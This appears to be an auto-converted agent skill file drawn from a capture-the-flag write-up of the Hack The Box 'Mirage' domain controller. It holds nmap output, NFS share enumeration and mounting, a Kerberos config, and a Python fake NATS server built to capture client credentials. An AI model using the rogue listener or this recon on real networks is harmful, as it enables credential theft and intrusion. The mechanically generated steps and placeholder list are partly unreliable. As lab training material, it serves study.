---
id: challenge-nmap-b58bca
name: Nmap (10c045)
description: As expected of another legendary AD domain machine by the author of Dark Corp, it is very challenging and crazy. Although it is rated as hard difficulty, I think it can be considered insane, especially the part of privilege escalation, which is full of rabbit holes. You have to try one by one and ensure the correct cache is exported.
category: misc
triggers: [nmap, ai_prompt_injection, ctf 11]
tools: [nmap, python, file, hashcat, responder, evil-winrm]
artifacts: [.pdf, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-a74ed8a023dd
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec, impacket, bloodhound]
---
# Nmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-a74ed8a023dd.json` (`TECH-247E6E0E4B7EF594`)
**Source validation:** `imported`

## When to use

- Nmap
- ai_prompt_injection
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Nmap 7.95 scan initiated Sun Jul 20 14:13:05 2025 as: /usr/lib/nmap/nmap --privileged -sC -sV -Pn -oN ./nmap.txt {target_ip}
Nmap scan report for {target_ip}
Host is up (0.43s latency).
Not shown: 985 closed tcp ports (reset)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-07-20 11:19:33Z)
111/tcp   open  rpcbind?
|_rpcinfo: ERROR: Script execution failed (use -d to debug)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: mirage.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc01.mirage.htb, DNS:mirage.htb, DNS:MIRAGE
| Not valid before: 2025-07-04T19:58:41
|_Not valid after:  2105-07-04T19:58:41
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: mirage.htb0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc01.mirage.htb, DNS:mirage.htb, DNS:MIRAGE
| Not valid before: 2025-07-04T19:58:41
|_Not valid after:  2105-07-04T19:58:41
2049/tcp  open  mountd        1-3 (RPC #100005)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: mirage.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc01.mirage.htb, DNS:mirage.htb, DNS:MIRAGE
| Not valid before: 2025-07-04T19:58:41
|_Not valid after:  2105-07-04T19:58:41
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: mirage.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc01.mirage.htb, DNS:mirage.htb, DNS:MIRAGE
| Not valid before: 2025-07-04T19:58:41
|_Not valid after:  2105-07-04T19:58:41
|_ssl-date: TLS randomness does not represent time
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
50300/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2025-07-20T11:20:47
|_  start_date: N/A
|_clock-skew: -2h59m07s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sun Jul 20 14:21:32 2025 -- 1 IP address (1 host up) scanned in 506.85 seconds
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** 2049/tcp open mountd 1-3 (RPC #100005) ┌──(wither㉿localhost)-[~/Templates/htb-labs/Mirage] └─$ showmount -e {target_ip} Export list for {target_ip}: /MirageReports (everyone)

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Mirage] └─$ mkdir /tmp/mirage ┌──(wither㉿localhost)-[~/Templates/htb-labs/Mirage] └─$ sudo mount -t nfs {target_ip}:/MirageReports /tmp/mirage

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: ┌──(root㉿localhost)-[/tmp/mirage] └─# ls Incident_Report_Missing_DNS_Record_nats-svc.pdf Mirage_Authentication_Hardening_Report.pdf

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** [libdefaults] dns_lookup_kdc = false dns_lookup_realm = false default_realm = MIRAGE.HTB [realms] MIRAGE.HTB = { kdc = dc01.MIRAGE.HTB admin_server = dc01.MIRAGE.HTB default_domain = MIRAGE.HTB } [domain_realm] .MIRAGE.HTB = MIRAGE.HTB MIRAGE.HTB = MIRAGE.HTB

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
import socket

print("[+] Fake NATS Server listening on 0.0.0.0:4222")
s = socket.socket()
s.bind(("0.0.0.0", 4222))
s.listen(5)

while True:
    client, addr = s.accept()
    print(f"[+] Connection from {addr}")

    # Send fake INFO (obligatoire pour handshake NATS)
    client.sendall(b'INFO {"server_id":"FAKE","version":"2.11.0","auth_required":true}\r\n')

    data = client.recv(1024)
    print("[>] Received:")
    print(data.decode())

    # Optional: respond with -ERR or close connection
    client.close()
```

## Placeholders to review

`PORT`, `STATE`, `SERVICE`, `VERSION`, `ERROR`, `RPC`, `MIRAGE`, `TLS`, `HTTPAPI`, `SSDP`, `DC01`, `CPE`, `NATS`, `INFO`, `FAKE`, `ERR`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
